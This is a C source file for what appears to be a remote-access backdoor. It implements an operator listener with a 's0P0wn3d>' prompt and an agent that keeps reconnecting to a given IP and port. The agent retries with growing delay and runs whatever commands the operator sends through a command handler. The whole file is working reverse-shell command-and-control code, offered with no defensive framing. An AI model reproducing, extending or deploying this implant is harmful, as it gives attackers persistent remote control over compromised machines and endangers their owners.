#define _DEFAULT_SOURCE

#include "../../includes/tunnel.h"
#include "../../includes/protocol.h"
#include "../../includes/commands.h"

#include <signal.h>

#ifdef _WIN32
#include <windows.h>
#define SLEEP(ms) Sleep(ms)
#else
#include <unistd.h>
#define SLEEP(ms) usleep((ms) * 1000)
#endif

static volatile int g_agent_up = 0;

void net_init(void)
{
#ifndef _WIN32
    signal(SIGPIPE, SIG_IGN);
#endif
#ifdef _WIN32
    WSADATA w;
    if (WSAStartup(MAKEWORD(2, 2), &w)) {
        fputs("WSAStartup failed\n", stderr);
        exit(1);
    }
#endif
}

void net_cleanup(void)
{
#ifdef _WIN32
    WSACleanup();
#endif
}

static sock_t create_socket(void)
{
    sock_t s = socket(AF_INET, SOCK_STREAM, 0);
    if (s == INVALID_SOCKET) {
        perror("socket");
        exit(1);
    }
    return s;
}

static void set_reuse(sock_t s)
{
    int one = 1;
    setsockopt(s, SOL_SOCKET, SO_REUSEADDR, (const char *)&one, sizeof(one));
}

static void bind_port(sock_t s, int port)
{
    struct sockaddr_in a;

    memset(&a, 0, sizeof(a));
    a.sin_family = AF_INET;
    a.sin_port = htons(port);
    a.sin_addr.s_addr = htonl(INADDR_ANY);

    if (bind(s, (struct sockaddr *)&a, sizeof(a)) < 0) {
        perror("bind");
        exit(1);
    }
}

sock_t make_server(int port)
{
    sock_t s = create_socket();
    sock_t c;

    set_reuse(s);
    bind_port(s, port);

    if (listen(s, 1) < 0) {
        perror("listen");
        exit(1);
    }

    puts("[+] Operator listening...");
    c = accept(s, NULL, NULL);
    CLOSESOCK(s);

    if (c == INVALID_SOCKET) {
        perror("accept");
        exit(1);
    }
    puts("[+] Agent connected");
    return c;
}

sock_t make_client(const char *ip, int port)
{
    sock_t s = create_socket();
    struct sockaddr_in a;

    memset(&a, 0, sizeof(a));
    a.sin_family = AF_INET;
    a.sin_port = htons(port);

    if (inet_pton(AF_INET, ip, &a.sin_addr) != 1) {
        CLOSESOCK(s);
        return INVALID_SOCKET;
    }

    if (connect(s, (struct sockaddr *)&a, sizeof(a)) < 0) {
        CLOSESOCK(s);
        return INVALID_SOCKET;
    }
    return s;
}

static void agent_loop(sock_t fd)
{
    char line[MAX_LINE];

    send_result(fd, "agent ready");

    while (recv_line(fd, line, sizeof(line)) > 0) {
        if (!strcmp(line, "exit")) {
            send_result(fd, "Bye");
            break;
        }
        handle_command(fd, line);
    }
}

static void agent_reconnect(const char *ip, int port)
{
    sock_t fd;
    int delay = 3000;

    while (1) {
        fd = make_client(ip, port);
        if (fd != INVALID_SOCKET) {
            agent_loop(fd);
            CLOSESOCK(fd);
            delay = 3000;
        } else {
            if (delay < 15000)
                delay += 2000;
        }
        SLEEP(delay);
    }
}

static void *recv_loop(void *arg)
{
    sock_t s = *(sock_t *)arg;
    char buf[MAX_LINE];
    int n;

    while ((n = recv(s, buf, sizeof(buf) - 1, 0)) > 0) {
        buf[n] = '\0';
        fputs(buf, stdout);
        fflush(stdout);
    }

    g_agent_up = 0;
    puts("\n[!] Agent disconnected");
    puts("[*] Press Enter to continue...");
    return NULL;
}

static void operator_loop(sock_t fd)
{
    char line[MAX_LINE];
    pthread_t t;

    g_agent_up = 1;
    pthread_create(&t, NULL, recv_loop, &fd);
    pthread_detach(t);

    printf("s0P0wn3d> ");
    fflush(stdout);

    while (fgets(line, sizeof(line), stdin)) {
        if (!g_agent_up)
            break;
        if (send_str(fd, line) < 0)
            break;
        printf("s0P0wn3d> ");
        fflush(stdout);
    }
}

static void operator_serve(int port)
{
    sock_t listen_fd;
    sock_t client_fd;

    listen_fd = create_socket();
    set_reuse(listen_fd);
    bind_port(listen_fd, port);

    if (listen(listen_fd, 1) < 0) {
        perror("listen");
        exit(1);
    }

    while (1) {
        puts("[+] Operator listening...");
        client_fd = accept(listen_fd, NULL, NULL);
        if (client_fd == INVALID_SOCKET) {
            perror("accept");
            continue;
        }
        puts("[+] Agent connected");
        operator_loop(client_fd);
        CLOSESOCK(client_fd);
        puts("[*] Waiting for next agent...");
    }
}

int tunnel(int ac, char **av)
{
    net_init();

    if (ac == 3 && !strcmp(av[1], "-l")) {
        operator_serve(atoi(av[2]));
    } else if (ac == 3) {
        agent_reconnect(av[1], atoi(av[2]));
    } else {
        fprintf(stderr, "Usage:\n");
        fprintf(stderr, "  Operator : %s -l <port>\n", av[0]);
        fprintf(stderr, "  Agent    : %s <ip> <port>\n", av[0]);
        net_cleanup();
        return 1;
    }

    net_cleanup();
    return 0;
}